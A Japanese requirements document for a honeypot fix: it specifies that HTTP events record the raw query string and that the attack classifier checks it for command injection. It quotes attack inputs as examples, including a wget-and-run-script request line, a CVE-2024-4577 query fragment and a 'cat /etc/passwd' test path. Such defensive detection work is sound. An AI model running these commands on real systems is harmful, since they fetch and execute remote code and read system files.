# Requirements Document: HTTP のクエリ文字列が記録されない問題の修正

## Introduction

2026-12-13 のローカル Docker でのブラックボックステストで、HTTP Honeypot がクエリ文字列（`?` より後ろ）を
記録していないことが分かった。`HTTPEventData.path` に `request.path`（aiohttp。クエリを含まない）を入れており、
クエリはヘッダーなど他のフィールドにも残らない。

影響:
- `/shell?cd+/tmp;wget+http://.../x.sh;sh+x.sh` が `/shell` としてしか記録されず、`suspicious_request`（LOW）になった
- CVE-2024-4577 の `?%ADd+allow_url_include%3d1+...` のような、クエリに入る攻撃の要が失われる

既存の分類テストは `path="/api?cmd=ls;cat /etc/passwd"` のように path にクエリを含めていたため、この問題を検出できなかった。

## Requirements

### Requirement 1: クエリ文字列の記録

1. THE HTTP_Honeypot SHALL HTTP イベント（`http_request` / `http_login_attempt`）の `raw_data.query` に、クエリ文字列を送られてきたまま（URL エンコード済み、大文字・小文字も変えない）記録する。
2. WHEN クエリ文字列が無い（`?` が無い、または `?` の後ろが空）, THE HTTP_Honeypot SHALL `query` を `null` とする。
3. THE HTTP_Honeypot SHALL `path` の内容（クエリを含まない）を変更しない。
4. THE HTTP_Honeypot SHALL `/login` の GET・POST・405 を含む、すべての HTTP イベントでクエリを記録する。

### Requirement 2: クエリの分類

1. THE AttackClassifier SHALL command_injection の検査対象に `query` を加え、送られてきたままの形と、URL デコードした形（`+` は空白）の両方を検査する。
2. THE AttackClassifier SHALL `query` が無いイベントの判定を変更しない。
